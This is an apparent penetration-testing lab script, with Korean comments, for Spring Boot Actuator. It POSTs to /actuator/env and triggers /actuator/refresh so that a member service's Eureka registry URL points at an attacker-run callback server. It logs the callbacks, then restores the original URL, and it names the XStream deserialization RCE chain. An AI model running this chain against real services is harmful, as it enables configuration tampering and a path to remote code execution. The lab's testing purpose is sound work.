#!/usr/bin/env python3
"""4단계 - 권한 상승·RCE 체인: /actuator/env POST + /actuator/refresh.

/actuator/env 에 POST 하면 실행 중인 애플리케이션의 설정 값을 바꿀 수 있다. 여기에
/actuator/refresh 를 호출하면 Eureka 클라이언트가 다시 만들어지면서 바뀐
eureka.client.serviceUrl.defaultZone 주소로 접속한다. 공격자는 이 콜백을 악의적인
레지스트리 응답(XStream 역직렬화 등)으로 바꿔 RCE 로 연결하는 체인을 시도한다.

이 랩에서는 체인의 앞부분(설정 변경 → refresh → 공격자 서버로의 아웃바운드 호출)까지
확인하고, 원래 주소로 되돌린다. 역직렬화 RCE 완결 여부는 검증하지 않는다.

게이트웨이 자체에는 무해한 키로 요청 패턴만 남기고, 실제 교체는 회원 서비스에 한다.

사용: python3 07_rce_env_chain.py [콜백 대기 초=45]
"""
import http.server
import sys
import threading
import time

import labhttp as L

STAGE = "4-env-refresh-chain"
KEY = "eureka.client.serviceUrl.defaultZone"
ORIGINAL = "http://eureka-server:8761/eureka/"
MEMBER = "module-svc-member"
LISTEN_PORT = 8081

callbacks = []


class CallbackHandler(http.server.BaseHTTPRequestHandler):
    """공격자의 가짜 Eureka 서버. 요청 사실만 기록하고 404 로 답한다."""

    def _handle(self):
        callbacks.append({
            "ts": L.now_iso(), "command": self.requestline, "client": self.client_address[0],
            "headers": {name: value for name, value in self.headers.items()},
        })
        L.log(f"  <<< CALLBACK {self.client_address[0]}  {self.requestline}  "
              f"UA={self.headers.get('User-Agent')!r}  Accept={self.headers.get('Accept')!r}")
        self.send_response(404)
        self.send_header("Content-Length", "0")
        self.end_headers()

    do_GET = _handle
    do_POST = _handle
    do_PUT = _handle
    do_DELETE = _handle

    def log_message(self, *args):
        pass


def post_env(target, name, value, note):
    row, _ = L.request("POST", L.url(f"{target}/actuator/env"), body={"name": name, "value": value},
                       stage=STAGE, note=note)
    return row


def post_refresh(target, note):
    row, _ = L.request("POST", L.url(f"{target}/actuator/refresh"), stage=STAGE, note=note)
    return row


def main():
    hold = int(sys.argv[1]) if len(sys.argv) > 1 else 45
    L.log("=== 4단계 RCE 체인: env POST + refresh ===")
    evidence = {"key": KEY, "original": ORIGINAL}

    attacker_ip = L.pod_ip()
    attacker_zone = f"http://{attacker_ip}:{LISTEN_PORT}/xstream"
    evidence["attacker_zone"] = attacker_zone
    server = http.server.ThreadingHTTPServer(("0.0.0.0", LISTEN_PORT), CallbackHandler)
    threading.Thread(target=server.serve_forever, daemon=True).start()

    # 게이트웨이: 무해한 키. 요청 패턴만 남긴다.
    L.log("--- 게이트웨이: 무해한 키 변경 ---")
    evidence["gateway_env_status"] = post_env("", "lab.probe", "from-attacker", "gateway benign env POST")["status"]
    evidence["gateway_refresh_status"] = post_refresh("", "gateway refresh")["status"]

    # 회원 서비스: Eureka 주소를 공격자 URL 로 교체
    L.log("--- 회원 서비스: eureka.client.serviceUrl.defaultZone 교체 ---")
    evidence["member_env_status"] = post_env(MEMBER, KEY, attacker_zone, "member env POST")["status"]
    evidence["member_refresh_status"] = post_refresh(MEMBER, "member refresh")["status"]

    L.log(f"콜백 대기 {hold}초 ...")
    time.sleep(hold)
    evidence["callbacks"] = list(callbacks)
    L.log(f"콜백 {len(callbacks)}건 수신")

    # 복구: 원래 주소로 되돌린다.
    L.log("--- 복구 ---")
    evidence["restore_env_status"] = post_env(MEMBER, KEY, ORIGINAL, "member env POST (restore)")["status"]
    evidence["restore_refresh_status"] = post_refresh(MEMBER, "member refresh (restore)")["status"]
    server.shutdown()

    healthy = L.wait_healthy(f"{MEMBER}/actuator/health", timeout=240)
    evidence["member_healthy_after_restore"] = healthy
    L.log(f"복구 후 회원 서비스 경로 정상: {healthy}")

    L.save("env-refresh-chain.json", evidence)
    L.log("저장: env-refresh-chain.json")


if __name__ == "__main__":
    main()
